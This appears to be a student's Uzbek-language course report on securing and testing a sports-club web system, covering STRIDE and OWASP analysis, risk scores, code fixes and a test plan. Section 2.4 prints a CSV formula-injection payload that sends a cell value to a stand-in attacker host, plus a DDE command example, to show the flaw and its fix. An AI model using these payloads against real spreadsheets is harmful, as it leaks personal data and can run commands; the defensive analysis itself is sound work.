# 4-topshiriq: Xavfsizlik, testlash va konfiguratsiyani boshqarish

**11-variant — «Sport Klub»**

| | |
|---|---|
| Fan | Dasturiy injiniringga kirish |
| Ta’lim yo‘nalishi | Dasturiy injiniring |
| Talaba | Faxriddinov Diyorbek Otabekovich |
| Guruh | 312-24 |
| Variant | 11 — «Sport Klub» |
| O‘qituvchi | Nuritdinov Nurbek |
| Kod (GitHub) | https://github.com/Diyorbek-Faxriddinov/sport-club |
| O‘zgartirish so‘rovi | https://github.com/Diyorbek-Faxriddinov/sport-club/issues/1 → https://github.com/Diyorbek-Faxriddinov/sport-club/pull/2 |

**Loyiha haqida qisqacha.** «Sport Klub» — sport klubi uchun veb-tizim. Unda mijozlar, abonementlar, to‘lovlar, mashg‘ulotlar jadvali, davomat va hisobotlar yuritiladi. Tizimda beshta rol bor: Administrator, Murabbiy, Klub egasi, Buxgalter va Mijoz. Texnologiyalar:

- frontend — React 19 + TypeScript;
- backend — Express 5 + MySQL 8 + Drizzle ORM;
- umumiy `packages/shared` paketi — tiplar, zod sxemalari, ruxsatlar va biznes qoidalari.

4-topshiriq 1–3-topshiriqlarda qurilgan kod ustida bajarildi:

1. Tizim xavfsizlik nuqtai nazaridan tahlil qilindi (CIA, STRIDE, OWASP).
2. Qora va oq quti testlari yozildi. Ular **5 ta haqiqiy nuqsonni** topdi: CSV formula in’eksiyasi, bcrypt 72 bayt kesilishi, zaif parol siyosati, parol almashgandan keyin ham ishlayveradigan eski sessiyalar va zaif bog‘liqlik. Barchasi tuzatildi.
3. Loyiha tarixi Git’da tarmoqlar, birlashtirishlar, konflikt, teglar, Issue va Pull Request orqali rasmiylashtirildi.

Hisobotdagi barcha raqamlar haqiqiy buyruqlar natijasidir. Ularning xom chiqishlari `docs/4-topshiriq/chiqishlar/` papkasida, rasmlarni qayta yaratuvchi skript esa `scripts/docs/rasmlar-4.mjs` da.

**Natijalar bir qarashda**

| Ko‘rsatkich | Natija |
|---|---|
| Xavfsizlik talablari (CIA) | 12 ta (XT-01…XT-12), barchasi tekshirildi va bajarildi |
| STRIDE tahdidlari | 10 ta; choralardan oldin 3 tasi kritik yoki yuqori (T1 = 16, T8 = 15, T2/T5 = 12), keyin hammasi ≤ 8 |
| Kodda tuzatilgan zaifliklar | 5 ta: CSV in’eksiyasi (A03), bcrypt kesilishi va zaif parol (A07), eski sessiyalar (A07), `react-router` (A06) + yangi IP cheklovi |
| Qora quti test holatlari | 15 ta: parol maydoni P-01…P-12, in’eksiya S-01…S-03 |
| Oq quti testlari | 22 ta; `passwordIssue()` va `FailureLimiter` uchun tarmoq qamrovi **100%** |
| Avtomatik testlar (jami) | 87 ta (web 7 + api 80), **87 tasi o‘tdi — 100%** |
| Test qamrovi (backend + shared) | qatorlar 94,5%, tarmoqlar 87,1%, funksiyalar 90,9% |
| Git | 28 ta commit (shu hisobot commiti bilan), 4 ta tarmoq birlashtirildi, 1 ta konflikt hal qilindi, 3 ta teg (v1.0, v1.1.0, v1.1.1) |
| O‘zgartirish so‘rovi | Issue #1 → `fix/1-sessiyalarni-bekor-qilish` → PR #2 (CI yashil) → birlashtirildi → v1.1.1 |

---

## I. Dasturiy ta’minot xavfsizligi

### 1. Xavfsizlik talablarini aniqlash

#### 1.1. Tizim saqlaydigan ma’lumotlar va ularning tasnifi

Ma’lumotlar to‘rt darajaga ajratildi:

- **Maxfiy** — sizib chiqsa, mijozga yoki klubga bevosita zarar yetadi.
- **Shaxsiy** — Shaxsga doir ma’lumotlar to‘g‘risidagi qonun bo‘yicha himoyalanadi.
- **Ichki** — faqat xodimlar uchun.
- **Ochiq** — maxfiylik talab qilinmaydi.

**1a-jadval.** Ma’lumotlarni muhimlik darajasi bo‘yicha tasniflash

| Ma’lumot | Qayerda saqlanadi | Daraja | Asosiy xavf | Himoya |
|---|---|---|---|---|
| Parollar | `users.password_hash` | **Maxfiy** | Hisobni egallash | bcrypt (cost 10), API javobiga hech qachon chiqmaydi |
| JWT kaliti, DB paroli | `apps/api/.env` (repoga kirmaydi) | **Maxfiy** | Istalgan foydalanuvchi nomidan token yasash | `.gitignore`, ishlab chiqarishda ≥ 32 belgi tekshiruvi |
| Sessiya tokenlari | Brauzer `localStorage` | **Maxfiy** | Seansni o‘g‘irlash | 8 soat muddat; parol almashganda bekor qilinadi (Issue #1) |
| Mijoz F.I.Sh., telefon, tug‘ilgan sana | `clients` | **Shaxsiy** | Shaxsiy ma’lumot sizishi | Rollar bo‘yicha kirish, eksportda in’eksiyadan himoya |
| To‘lovlar (summa, usul, sana) | `payments` | **Shaxsiy / moliyaviy** | Soxtalashtirish, sizish | Faqat admin/buxgalter, CHECK (summa > 0), audit |
| Abonementlar, davomat | `memberships`, `attendance` | Ichki | Noto‘g‘ri hisob-kitob | Tranzaksiya, noyob indekslar |
| Audit jurnali | `audit_log` | Ichki | Izni yo‘qotish (inkor) | Faqat qo‘shiladi, ilovada o‘chirish yo‘q |
| Tariflar, guruhlar, jadval | `plans`, `training_groups`, `classes` | Ochiq (klub ichida) | — | Yozish faqat admin |

Karta raqamlari tizimda **saqlanmaydi**: to‘lov faqat «naqd / karta / o‘tkazma» belgisi bilan qayd etiladi. Shuning uchun PCI DSS talablari loyiha doirasiga kirmaydi.

#### 1.2. CIA tamoyillari bo‘yicha xavfsizlik talablari

Har bir talab o‘lchanadigan qilib yozildi, ya'ni aniq son, holat kodi yoki vaqt bilan. Har biri avtomatik test, buyruq yoki bazaga so‘rov bilan tekshirildi. «Natija» ustunida tekshiruvning haqiqiy natijasi berilgan.

**1-jadval.** Xavfsizlik talablari

| ID | Xavfsizlik talabi | Tamoyil | Tekshirish usuli | Natija |
|---|---|---|---|---|
| XT-01 | Parollar faqat bcrypt (cost = 10) xeshi sifatida saqlanadi; API javobida `password`/`passwordHash` maydoni bo‘lmaydi | Maxfiylik | Bazaga SQL so‘rov (`REGEXP '^\$2[aby]\$10\$'`) + integratsion test «javobda parol xeshi yo‘q» | 7/7 xesh bcrypt-10, uzunligi 60; test o‘tdi |
| XT-02 | Bitta login bo‘yicha 5 marta xato kirilsa, hisob 15 daqiqaga bloklanadi (429); blok bazada saqlanadi | Maxfiylik | Qora quti testi «5 xato urinish → 429» | O‘tdi |
| XT-03 | Ma’lumotlar bazasining zaxira nusxasi olinadi va ≤ 5 daqiqada tiklanadi; tiklangan bazada barcha jadvallardagi yozuvlar soni 100% mos | Mavjudlik | `mysqldump` → vaqtinchalik bazaga tiklash → yozuvlar sonini solishtirish (1-rasm) | 1431 yozuv, 11/11 jadval mos; jami 0,95 s |
| XT-04 | Noto‘g‘ri ma’lumot ikki qatlamda rad etiladi: API (zod → 422) va baza (CHECK: summa > 0, tugash ≥ boshlanish, narx ≥ 0) | Yaxlitlik | `information_schema.CHECK_CONSTRAINTS` so‘rovi + 422 testlari | 5 ta CHECK cheklovi bor; testlar o‘tdi |
| XT-05 | Har bir yozish amali audit jurnaliga yoziladi (kim, qachon, nima) | Hisobdorlik / yaxlitlik | Integratsion test «abonement sotilganda audit yoziladi» | O‘tdi |
| XT-06 | Bitta IP manzildan 15 daqiqada 30 ta muvaffaqiyatsiz kirishdan keyin 429 qaytadi (`LOGIN_IP_MAX_FAILURES`) | Maxfiylik / mavjudlik | Oq quti testlari + curl bilan namoyish, chegara 3 (5-rasm) | 4-urinish → 429 |
| XT-07 | Barcha SQL so‘rovlar parametrli; in’eksiya satrlari ma’lumot qaytarmaydi | Yaxlitlik / maxfiylik | Qora quti S-01…S-03 | O‘tdi |
| XT-08 | Parol 8–72 bayt (UTF-8), kamida bitta harf va bitta raqam | Maxfiylik | Qora quti P-01…P-12 + oq quti testlari | O‘tdi (tuzatishdan oldin 6 ta test o‘tmagan) |
| XT-09 | Parol o‘zgartirilganda yoki admin tomonidan tiklanganda eski tokenlar keyingi so‘rovdayoq 401 oladi | Maxfiylik | Integratsion testlar (Issue #1) | O‘tdi (tuzatishdan oldin 2 ta test o‘tmagan) |
| XT-10 | Eksport qilingan CSV faylda formula bajarilmaydi (`= + - @` bilan boshlangan matn oldiga `'` qo‘yiladi) | Yaxlitlik | Birlik testlari (web) | O‘tdi (tuzatishdan oldin 2 ta test o‘tmagan) |
| XT-11 | Ishlab chiqarish bog‘liqliklarida yuqori yoki kritik darajadagi ma’lum zaiflik yo‘q | Yaxlitlik / mavjudlik | `npm audit --omit=dev --audit-level=high` (CI’da har push’da) | 0 ta (oldin: `react-router` — high) |
| XT-12 | HTTP javoblarida xavfsizlik sarlavhalari bor (CSP, HSTS, `nosniff`, `X-Frame-Options`), `X-Powered-By` yo‘q; 100 KB dan katta so‘rov tanasi rad etiladi (413); ishlab chiqarishda `JWT_SECRET` < 32 belgi bo‘lsa server ishga tushmaydi | Maxfiylik / mavjudlik | `fetch` bilan sarlavhalarni o‘qish, 200 KB so‘rov, `NODE_ENV=production` sinovi (2-rasm) | Barcha sarlavhalar bor; 413; server ishga tushmadi |

![1-rasm. XT-03: zaxira nusxa olish va tiklash sinovi (sportklub_hisobot → vaqtinchalik baza)](rasmlar/09-zaxira-tiklash.png)

![2-rasm. XT-12: helmet xavfsizlik sarlavhalari va so‘rov hajmi cheklovi](rasmlar/10-xavfsizlik-sarlavhalari.png)

XT-03 sinovi ishchi bazaga (`sportklub_app`) tegmasdan o‘tkazildi. Sinov hisobot uchun alohida yaratilgan `sportklub_hisobot` bazasida va vaqtinchalik `sportklub_restore_test` bazasida bajarildi, so‘ng vaqtinchalik baza o‘chirildi. Baza paroli buyruq qatorida ko‘rinmasligi uchun `MYSQL_PWD` muhit o‘zgaruvchisi orqali berildi. «Har kuni» qismi hozircha avtomatlashtirilmagan: zaxirani Windows Task Scheduler yoki `cron` orqali har kuni ishga tushirish tavsiya sifatida 2.5-bandda keltirilgan.

### 2. Tahdid va zaifliklarni tahlil qilish

#### 2.1. STRIDE bo‘yicha tahdidlar

Tahdidlar tizimning ishonch chegaralari bo‘yicha qidirildi:

- brauzer ↔ API (login, token, so‘rovlar);
- API ↔ MySQL (SQL so‘rovlar);
- tizim ↔ tashqi dastur (CSV fayl Excel’da ochiladi);
- ishlab chiquvchi ↔ GitHub (kod, sozlamalar, bog‘liqliklar).

STRIDE’ning oltita toifasining har biridan kamida bitta tahdid topildi.

**2-jadval.** «Sport Klub» uchun STRIDE tahdidlari

| № | STRIDE | Tahdid (loyihada qanday ko‘rinishda) | Buziladigan xususiyat | Mavjud / qo‘shilgan himoya |
|---|---|---|---|---|
| T1 | Spoofing | Parolni tanlab buzish va *password spraying*: bitta keng tarqalgan parol (masalan, `Sport2026`) ko‘p loginlarda sinaladi, har bir login uchun 5 tadan kam urinish bilan | Autentifikatsiya | Login bo‘yicha blok (5 → 15 daq.) bor edi; **IP bo‘yicha cheklov qo‘shildi** (30 xato / 15 daq.) |
| T2 | Spoofing | Zaif parol siyosati: `123456` qabul qilinardi; 72 baytdan uzun parol bcrypt’da jimgina kesilardi (P-12) | Autentifikatsiya | **Parol siyosati** 8–72 bayt + harf + raqam |
| T3 | Spoofing | O‘g‘irlangan JWT parol almashgandan keyin ham 8 soat ishlaydi | Autentifikatsiya | **`token_version`** (Issue #1) |
| T4 | Tampering | Qidiruv yoki login maydonida SQL-in’eksiya | Yaxlitlik, maxfiylik | Drizzle parametrli so‘rovlari, LIKE belgilarini ekranlash |
| T5 | Tampering | CSV formula in’eksiyasi: mijoz ismiga `=HYPERLINK(...)` yoziladi, buxgalter eksportni Excel’da ochganda formula bajariladi | Yaxlitlik, maxfiylik | **Formulani zararsizlantirish** (`neutralizeFormula`) |
| T6 | Repudiation | Xodim to‘lovni o‘chirib, keyin «men qilmadim» deydi | Hisobdorlik | Audit jurnali (kim, qachon, nima) |
| T7 | Information disclosure | Rol chegarasidan chiqish: murabbiy boshqa guruh mijozlarini, mijoz boshqa mijoz to‘lovlarini ko‘radi (IDOR) | Maxfiylik | Ruxsatlar har so‘rovda serverda tekshiriladi (`can()`), mijozga faqat o‘z `clientId` beriladi |
| T8 | Information disclosure | `.env` (DB paroli, `JWT_SECRET`) yoki uning nusxasi repozitoriyga tushadi | Maxfiylik | `.gitignore`, bo‘sh `.env.example`, push oldidan butun tarixni skanerlash |
| T9 | Denial of Service | Login endpoint’iga ommaviy so‘rovlar (har biri CPU’ni band qiluvchi bcrypt hisobi) yoki juda katta JSON | Mavjudlik | IP cheklovi (xato urinishlar), `express.json` 100 KB limit (413) |
| T10 | Elevation of privilege | Zaif bog‘liqlik orqali hujum (`react-router` 7.18.4 — GHSA-qhgm-jj2j-75wj, prototip ifloslanishi) | Avtorizatsiya, yaxlitlik | **7.18.7 ga yangilandi**, CI’da `npm audit` |

#### 2.2. OWASP Top 10 (2021) bo‘yicha tekshiruv

**2a-jadval.** OWASP Top 10 toifalarining loyihaga tegishliligi

| OWASP | Loyihada tekshirilgan joy | Holat |
|---|---|---|
| A01 Broken Access Control | Har bir marshrut `allow('…')` bilan himoyalangan; «Rollar va ruxsatlar» testlari (murabbiy, mijoz, buxgalter, egasi) | ✔ zaiflik topilmadi |
| A02 Cryptographic Failures | bcrypt, JWT HS256, `JWT_SECRET` ≥ 32 belgi (prod) | ✔; HTTPS joylashtirishda (tavsiya) |
| A03 Injection | SQL — parametrli (S-01…S-03 o‘tdi); **CSV formula in’eksiyasi topildi** | ✖ → **tuzatildi** (ee6b115) |
| A04 Insecure Design | Login blok faqat login bo‘yicha edi — *password spraying* himoyasiz | ✖ → **IP cheklovi** (f157553) |
| A05 Security Misconfiguration | helmet sarlavhalari, `X-Powered-By` o‘chirilgan, `trust proxy` faqat loopback | ✔ |
| A06 Vulnerable and Outdated Components | `npm audit`: `react-router` — high | ✖ → **7.18.7** (af62c70); qolgan 4 ta moderate faqat dev-vosita `drizzle-kit` ichida |
| A07 Identification and Authentication Failures | **Zaif parol siyosati, bcrypt 72 bayt kesilishi, eski sessiyalar** | ✖ → **tuzatildi** (19272ef, PR #2) |
| A08 Software and Data Integrity Failures | `package-lock.json` manifest bilan mos emas edi (`npm ci` yiqilardi) | ✖ → sinxronlandi, CI `npm ci` bilan tekshiradi |
| A09 Security Logging and Monitoring Failures | Audit jurnali bor; muvaffaqiyatsiz kirishlar `login_attempts` da | ✔ qisman (markazlashgan monitoring yo‘q — tavsiya) |
| A10 SSRF | Server tashqi URL’ga so‘rov yubormaydi | ✔ tegishli emas |

![3-rasm. npm audit: tuzatishdan oldin va keyin (A06)](rasmlar/07-npm-audit.png)

#### 2.3. Risklarni baholash

Har bir tahdid uchun ikkita baho qo‘yildi:

- **ehtimollik** (1 — deyarli imkonsiz … 5 — kutilgan hodisa);
- **ta’sir** (1 — sezilmaydi … 5 — shaxsiy yoki moliyaviy ma’lumotlarning ommaviy sizishi).

Risk = ehtimollik × ta’sir. Daraja shkalasi: 1–4 past, 5–9 o‘rta, 10–14 yuqori, 15–25 kritik. Ta’sir himoya choralari bilan odatda kamaymaydi, chunki ma’lumot o‘sha-o‘sha qoladi. Kamayadigani ehtimollik.

**3-jadval.** Tahdidlar va zaifliklar reestri

| № | Tahdid / zaiflik | Ehtimollik | Ta’sir | Risk (oldin) | Ko‘rilgan chora | Risk (keyin) | Tavsiya |
|---|---|---|---|---|---|---|---|
| T1 | Brute force / password spraying | 4 | 4 | **16 (kritik)** | IP cheklovi 30/15 daq. + login blok 5/15 daq. | 2 × 4 = 8 (o‘rta) | Admin va buxgalter uchun 2FA (TOTP); reverse-proxy (nginx) darajasida rate limit |
| T2 | Zaif parol, bcrypt 72 bayt kesilishi | 3 | 4 | 12 (yuqori) | `passwordIssue()`: 8–72 bayt, harf + raqam | 1 × 4 = 4 (past) | Mashhur parollar ro‘yxati bilan solishtirish (masalan, «Have I Been Pwned» k-anonimlik API) |
| T3 | O‘g‘irlangan JWT parol almashgandan keyin ham ishlaydi | 2 | 4 | 8 (o‘rta) | `users.token_version` + `tv` (PR #2) | 1 × 4 = 4 (past) | Tokenni `HttpOnly` cookie’ga ko‘chirish, muddatni 8 soatdan qisqartirib *refresh token* qo‘shish |
| T4 | SQL-in’eksiya | 2 | 5 | 10 (yuqori) | Drizzle parametrli so‘rovlari, LIKE ekranlash, S-testlar | 1 × 5 = 5 (o‘rta) | Xom `sql` shablonlarini kod tekshiruvida taqiqlash; DB foydalanuvchisi `root` emas, faqat ilova bazasiga huquq |
| T5 | CSV formula in’eksiyasi | 3 | 4 | 12 (yuqori) | `neutralizeFormula()` + testlar | 1 × 4 = 4 (past) | Mijoz ismi maydonida `= + @` bilan boshlanishni kiritishda ham rad etish |
| T6 | Amaldan tonish (repudiation) | 2 | 3 | 6 (o‘rta) | Audit jurnali | 2 × 3 = 6 (o‘rta) | Ilova DB foydalanuvchisidan `audit_log` ustidagi `UPDATE/DELETE` huquqini olib qo‘yish; jurnal nusxasini alohida saqlash |
| T7 | Rol chegarasidan chiqish (IDOR) | 2 | 4 | 8 (o‘rta) | Serverdagi ruxsat matritsasi, rol testlari | 1 × 4 = 4 (past) | Har bir yangi marshrut uchun «ruxsatsiz rol → 403» testini majburiy qilish |
| T8 | Maxfiy kalitlar repozitoriyga tushishi | 3 | 5 | **15 (kritik)** | `.gitignore`, bo‘sh `.env.example`, push oldidan skan (0 ta topildi) | 1 × 5 = 5 (o‘rta) | CI’ga `gitleaks` qo‘shish; kalit sizsa darhol almashtirish (rotation) |
| T9 | Login’ga ommaviy so‘rov (DoS) | 3 | 3 | 9 (o‘rta) | IP cheklovi, 100 KB limit | 2 × 3 = 6 (o‘rta) | Muvaffaqiyatli so‘rovlarni ham cheklash (nginx `limit_req`), ishlab chiqarishda bir nechta jarayon (PM2 cluster) |
| T10 | Zaif bog‘liqlik (A06) | 2 | 4 | 8 (o‘rta) | `react-router` 7.18.7, CI’da `npm audit` | 1 × 4 = 4 (past) | Dependabot yoki Renovate bilan avtomatik yangilash PR’lari |

![4-rasm. Risk matritsasi (ehtimollik × ta’sir): a) choralardan oldin, b) keyin](rasmlar/11-xavf-matritsasi.png)

**Tahlil.** Choralardan oldin ikkita tahdid kritik zonada edi:

- T1 — login himoyasi faqat bitta hisobni qo‘riqlardi;
- T8 — maxfiy kalitlar. Ishlab chiqish jarayonida `.env.example` faylining ishchi nusxasiga haqiqiy qiymatlar yozib qo‘yilgan holat aniqlangan edi. U commit qilinmagan, bo‘sh qiymatlarga qaytarildi.

Uchta tahdid (T2, T4, T5) yuqori zonada edi. Choralardan keyin birorta tahdid 8 balldan oshmaydi. Qoldiq xavf eng katta bo‘lgan T1 (8) uchun keyingi qadam — 2FA.

#### 2.4. Koddagi zaiflik va uning tuzatilishi: CSV formula in’eksiyasi (A03)

**Zaiflik.** «Mijozlar» va «To‘lovlar» sahifalarida CSV eksport bor. Buxgalter bu faylni Excel’da ochadi. Excel `=`, `+`, `-`, `@` bilan boshlanadigan katakni **formula sifatida bajaradi**, katak qo‘shtirnoq ichida bo‘lsa ham.

Hujum ssenariysi:

1. Mijoz ro‘yxatdan o‘tishda (yoki uni kiritayotgan xodim) ism maydoniga quyidagini yozadi: `=HYPERLINK("http://evil.example/?d="&B2;"Batafsil")`.
2. Buxgalter eksport faylini ochadi.
3. Katak bosilganda qo‘shni katakdagi telefon raqami hujumchi serveriga yuboriladi.

Eski Excel versiyalarida DDE formulalari (`=cmd|'/c …'!A1`) orqali buyruq bajarish ham mumkin bo‘lgan.

Zaif versiya (tuzatishdan oldin, `apps/web/src/lib/export/exporters.ts`, `ee6b115^` commiti):

```ts
const text = (v: Cell) => (v === null || v === undefined ? '' : String(v));

export class CsvExporter implements Exporter {
  render({ header, rows }: TableData): string {
    const esc = (v: Cell) => {
      const s = text(v);                       // ← katak qiymati o‘zgarishsiz yoziladi
      return /[";\n\r]/.test(s) ? `"${s.replace(/"/g, '""')}"` : s;
    };
    return '﻿' + [header, ...rows].map((r) => r.map(esc).join(';')).join('\r\n');
  }
}
```

Xavfsiz versiya (commit `ee6b115`):

```ts
/** Excel «=», «+», «-», «@», TAB yoki CR bilan boshlangan katakni formula sifatida bajaradi */
const FORMULA_START = /^[=+\-@\t\r]/;
export function neutralizeFormula(v: Cell): string {
  const s = text(v);
  // Faqat MATN qiymatlar: -350000 kabi sonlar o‘zgarmaydi
  return typeof v === 'string' && FORMULA_START.test(s) ? `'${s}` : s;
}

export class CsvExporter implements Exporter {
  render({ header, rows }: TableData): string {
    const esc = (v: Cell) => {
      const s = neutralizeFormula(v);
      return /[";\n\r]/.test(s) ? `"${s.replace(/"/g, '""')}"` : s;
    };
    return '﻿' + [header, ...rows].map((r) => r.map(esc).join(';')).join('\r\n');
  }
}
```

Natija. Ikkala versiya bir xil qator bilan ishga tushirildi (`chiqishlar/csv-namuna.txt`):

```
Zaif versiya:    "=HYPERLINK(""http://evil.example/?d=""&B2;""Batafsil"")";+998 90 111 22 33;-350000;@SUM(1+1)
Xavfsiz versiya: "'=HYPERLINK(""http://evil.example/?d=""&B2;""Batafsil"")";'+998 90 111 22 33;-350000;'@SUM(1+1)
```

Zaif versiyada Excel birinchi va to‘rtinchi kataklarni formula sifatida bajaradi. `+998 …` telefoni esa son sifatida o‘qilib, «buziladi». Xavfsiz versiyada `'` belgisi Excel’ga «bu matn» deydi: katak ekranda xuddi kiritilgandek ko‘rinadi, ammo bajarilmaydi. Haqiqiy son `-350000` o‘zgarmagan, chunki u `string` emas. Bu holat alohida test bilan qotirilgan, shunda tuzatish raqamli hisobotlarni buzmaydi.

#### 2.5. Boshqa tuzatishlar

**Parol siyosati (T2, XT-08).** Avval zod sxemasida `z.string().min(6).max(100)` bor edi, shuning uchun:

- `123456` qabul qilinardi;
- 80 belgili parolning faqat dastlabki 72 bayti bcrypt’ga ta’sir qilardi.

P-12 testi buni amalda isbotladi: 80 belgili parol bilan yaratilgan hisobga **oxiri boshqa** parol bilan kirildi. Endi siyosat bitta funksiyada joylashgan. Undan forma, API va demo (mock) server birgalikda foydalanadi:

```ts
// packages/shared/src/password.ts
export const PASSWORD_MIN_LENGTH = 8;
export const PASSWORD_MAX_BYTES = 72;
const encoder = new TextEncoder();

export function passwordIssue(password: string): string | null {
  if ([...password].length < PASSWORD_MIN_LENGTH) return `Parol kamida ${PASSWORD_MIN_LENGTH} belgidan iborat bo'lsin`;   // B1
  if (encoder.encode(password).length > PASSWORD_MAX_BYTES) return `Parol juda uzun: …`;                                 // B2
  if (!/\p{L}/u.test(password)) return "Parolda kamida bitta harf bo'lsin";                                              // B3
  if (!/\p{Nd}/u.test(password)) return "Parolda kamida bitta raqam bo'lsin";                                            // B4
  return null;                                                                                                            // B5
}
```

Uzunlik **baytlarda** o‘lchanadi, chunki kirill harfi UTF-8 da 2 bayt joy oladi. Masalan, 37 ta kirill belgidan iborat parol allaqachon 73 bayt bo‘ladi (P-11).

**IP bo‘yicha cheklov (T1, T9, XT-06).** Yangi `FailureLimiter` klassi (`apps/api/src/lib/rate-limit.ts`) bitta IP’dan kelgan muvaffaqiyatsiz kirishlarni sirpanuvchi 15 daqiqalik oynada sanaydi. Chegara (standart 30 ta) `LOGIN_IP_MAX_FAILURES` muhit o‘zgaruvchisi bilan sozlanadi. Soat konstruktorga tashqaridan beriladi, shuning uchun oq quti testlari 15 daqiqa kutmasdan vaqtni «suradi».

![5-rasm. IP cheklovi amalda: LOGIN_IP_MAX_FAILURES=3 bilan to‘rt xil loginga urinish — 4-so‘rovdan boshlab 429, hatto to‘g‘ri admin paroli bilan ham](rasmlar/06-ip-cheklov-429.png)

**Eski sessiyalarni bekor qilish (T3, XT-09).** Bu o‘zgarish rasmiy o‘zgartirish so‘rovi sifatida bajarildi (Issue #1 → PR #2). Batafsil — 6.2-bandda.

---

## II. Dasturiy ta’minotni testlash

### 3. Testlash rejasi

#### 3.1. V-modeli bo‘yicha test darajalari

![6-rasm. V-modeli: loyihalash bosqichlari va «Sport Klub»dagi mos test darajalari](rasmlar/12-v-model.png)

**3a-jadval.** «Sport Klub» test darajalari

| Daraja | Nimani tekshiradi | Loyihadagi testlar | Usul | Soni |
|---|---|---|---|---|
| Modul (unit) | Alohida funksiya va klass | `apps/api/test/security.unit.test.ts`, `apps/api/test/patterns.test.ts`, `apps/web/test/exporters.test.ts` | Oq quti, avtomatik | 22 + 10 + 7 |
| Integratsion | API + MySQL + frontendning HTTP klienti birgalikda | `apps/api/test/api.test.ts` (har safar toza `sportklub_test` bazasi) | Qora quti, avtomatik | 48 (shu jumladan P, S, Issue #1) |
| Tizim | Butun tizim real muhitda | GitHub Actions CI (typecheck, build, barcha testlar, `npm audit`); curl bilan 429; zaxira/tiklash; xavfsizlik sarlavhalari | Qora quti, avtomatik + qo‘lda | 6 ta tekshiruv |
| Qabul | Foydalanuvchi vazifalarini bajara oladimi | 3-topshiriqdagi 4 ta foydalanuvchi vazifasi bo‘yicha sinov | Qora quti, qo‘lda | rejada (6-jadval xulosasiga qarang) |

#### 3.2. Test rejasi (IEEE 829 asosida)

**4-jadval.** «Sport Klub» v1.1 test rejasi

| Bo‘lim | Mazmuni |
|---|---|
| 1. Maqsad va ko‘lam | **Maqsad:** v1.1 relizida xavfsizlik talablari XT-01…XT-12 bajarilishini va avvalgi funksiyalar buzilmaganini (regressiya) tasdiqlash. **Test qilinadi:** autentifikatsiya (login, blok, IP cheklovi, parol o‘zgartirish, sessiyalar), parol siyosati, rollar bo‘yicha ruxsatlar, mijoz qidiruvi (in’eksiya), CSV/JSON eksport, abonement sotish (Facade + audit), jadval to‘qnashuvlari, zaxira/tiklash. **Test qilinmaydi:** brauzerlararo moslik (faqat Chrome), yuklama testi (100+ parallel foydalanuvchi), mobil ilova (yo‘q), uchinchi tomon kutubxonalarining ichki kodi, SMS shlyuzi (mock) |
| 2. Test obyektlari | `packages/shared/src/password.ts` (`passwordIssue`), `apps/api/src/lib/rate-limit.ts` (`FailureLimiter`), `apps/api/src/routes/auth.ts` (`/login`, `/password`, `/me`), `apps/api/src/lib/auth.ts` (`authenticate`, `signToken`), `apps/api/src/routes/users.ts`, `apps/api/src/routes/clients.ts` (qidiruv), `apps/web/src/lib/export/exporters.ts`; ekranlar: Kirish, Sozlamalar (parol), Xodimlar, Mijozlar (eksport) |
| 3. Testlash yondashuvi | Darajalar — 3a-jadval. **Qora quti:** ekvivalent sinflar va chegaraviy qiymatlar (parol maydoni), hujum satrlari (in’eksiya). **Oq quti:** tarmoqlar bo‘yicha qamrov (*branch coverage*), har bir `if` ham rost, ham yolg‘on tomonga o‘tadi. **Regressiya:** 1–3-topshiriqlardagi 45 ta test har o‘zgarishda qayta ishga tushadi. **Nuqson tuzatish tartibi:** avval nuqsonni ko‘rsatuvchi test (RED), keyin tuzatish (GREEN). Barcha testlar avtomatik (`node:test`) |
| 4. Test muhiti | Windows 11 Pro; Node.js 24.17.0, npm 11.0.0; MySQL 8.0.43 (alohida `sportklub_test` bazasi, har yugurishda qayta yaratiladi); Google Chrome 158; CI: GitHub Actions, `ubuntu-latest` + `mysql:8.0` konteyneri. Vositalar: `node:test` + `tsx`, `node --experimental-test-coverage`, `npm audit`, `curl`, `mysqldump`. Test ma’lumotlari: demo urug‘ (60 mijoz, 5 rol), har bir test o‘z foydalanuvchisini noyob nom bilan yaratadi |
| 5. Kirish va chiqish mezonlari | **Kirish:** kod `npm run typecheck` dan xatosiz o‘tadi; test bazasi migratsiyalari qo‘llanadi; test holatlari yozilgan. **Chiqish (reliz):** kritik va o‘rta nuqson ochiq emas; testlardan o‘tish ≥ 95%; backend + shared qator qamrovi ≥ 70%, yangi xavfsizlik funksiyalarida tarmoq qamrovi 100%; `npm audit --omit=dev` da high/critical yo‘q; CI yashil |
| 6. Jadval va mas’ullar | 1-kun — xavfsizlik tahlili va test holatlarini loyihalash; 2-kun — qora quti testlarini yozish va tuzatishdan oldin yugurish; 3-kun — tuzatishlar, oq quti testlari, qamrov; 4-kun — Issue #1, CI, hisobot. Bajaruvchi: Faxriddinov D. (dasturchi va tester). Kod tekshiruvi: PR orqali, CI avtomatik tekshiruvi bilan |
| 7. Risklar | **Bitta odam ham yozadi, ham test qiladi** (ko‘r nuqtalar) → oldindan yozilgan qora quti holatlari, 3-topshiriqdagi tengdoshlar sinovi. **Test bazasi bilan ishchi baza aralashib ketishi** → test `DB_NAME` ga `_test` qo‘shimchasini majburan qo‘shadi. **Testning o‘zi xato bo‘lishi** (S-02 da shunday bo‘ldi) → har bir yiqilgan test sababi bazadagi ma’lumot bilan tekshiriladi. **Login bloklari testlarga xalal berishi** → har test o‘z foydalanuvchisini yaratadi, IP chegarasi (30) test to‘plamidagi xato urinishlardan katta |

### 4. Oq va qora quti testlash

#### 4.1. Qora quti: parol maydoni

Test obyekti — xodim yaratish (`POST /api/users`) va parol o‘zgartirishdagi «Parol» maydoni. Talab XT-08: 8–72 bayt, kamida bitta harf va bitta raqam.

**4a-jadval.** Ekvivalent sinflar

| Sinf | Ta’rif | Turi | Vakil |
|---|---|---|---|
| V1 | 8 belgi ≤ uzunlik, ≤ 72 bayt, harf + raqam bor | To‘g‘ri | `abcdefgh1` |
| I1 | Uzunlik < 8 belgi | Noto‘g‘ri | `abcdef1` |
| I2 | Hajm > 72 bayt | Noto‘g‘ri | 73 ta lotin belgi |
| I3 | Raqam yo‘q | Noto‘g‘ri | `abcdefgh` |
| I4 | Harf yo‘q | Noto‘g‘ri | `12345678` |
| I5 | Bo‘sh satr | Noto‘g‘ri | `""` |

Chegaraviy qiymatlar: 7 / **8** / 9 belgi (pastki chegara) va 72 / **73** bayt (yuqori chegara). Yuqori chegara ikki marta tekshirildi: lotin (1 bayt/belgi) va kirill (2 bayt/belgi) harflari bilan. Kirill holatida belgilar soni 72 dan ancha kam bo‘lsa ham, bayt chegarasi oshadi.

**5-jadval.** Qora quti test holatlari — parol maydoni (`apps/api/test/api.test.ts`)

